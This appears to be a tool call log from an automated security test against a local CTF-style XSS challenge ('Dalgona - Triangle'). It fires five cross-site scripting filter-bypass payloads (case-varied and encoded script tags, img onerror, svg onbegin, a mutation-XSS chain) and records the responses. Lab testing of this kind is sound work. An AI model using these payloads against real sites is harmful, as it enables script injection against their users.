# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: xss_bypass_keyword_filter
- **Call ID**: 3EOUYtk4gEjvi9JJo3zVRjB6vqZ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32811
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: GET
paths: |-
    /page?name=<ScRiPt>alert('XSS')</ScRiPt>
    /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E
    /page?name=<img/src=x onerror=alert('XSS')>
    /page?name=<svg><animate onbegin=alert('XSS') attributeName=x dur=1s>
    /page?name=<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=x onerror=alert('XSS')&gt;">
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?name=<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=x onerror=alert('XSS')&gt;"> -> Status: 0, Size: 0 bytes
[info] [2/5] /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E -> Status: 200, Size: 815 bytes
[info] [4/5] /page?name=<svg><animate onbegin=alert('XSS') attributeName=x dur=1s> -> Status: 0, Size: 0 bytes
[info] [1/5] /page?name=<ScRiPt>alert('XSS')</ScRiPt> -> Status: 200, Size: 815 bytes
[info] [3/5] /page?name=<img/src=x onerror=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3440541582.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=x onerror=alert('XSS')&gt;">
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;math&gt;&lt;mtext&gt;&lt;table&gt;&lt;mglyph&gt;&lt;style&gt;&lt;!--&lt;/style&gt;&lt;img title="--&amp;gt;&amp;lt;img src=x onerror=alert(\'XSS\')&amp;gt;"&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #2 ---
Path: /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E
Status: 200
Size: 815 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 10:05:59 GMT
Content-Length: 815


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss12.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=<svg><animate onbegin=alert('XSS') attributeName=x dur=1s>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;svg&gt;&lt;animate onbegin=alert('XSS') attributeName=x dur=1s&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #1 ---
Path: /page?name=<ScRiPt>alert('XSS')</ScRiPt>
Status: 200
Size: 815 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 10:05:59 GMT
Content-Length: 815


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss12.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=<img/src=x onerror=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;img/src=x onerror=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>




[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=<math><mtext><table><mglyph><style...   0        0         
[info] 2      /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E   200      815       
[info] 4      /page?name=<svg><animate onbegin=alert('XSS')...   0        0         
[info] 1      /page?name=<ScRiPt>alert('XSS')</ScRiPt>           200      815       
[info] 3      /page?name=<img/src=x onerror=alert('XSS')>        0        0         
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
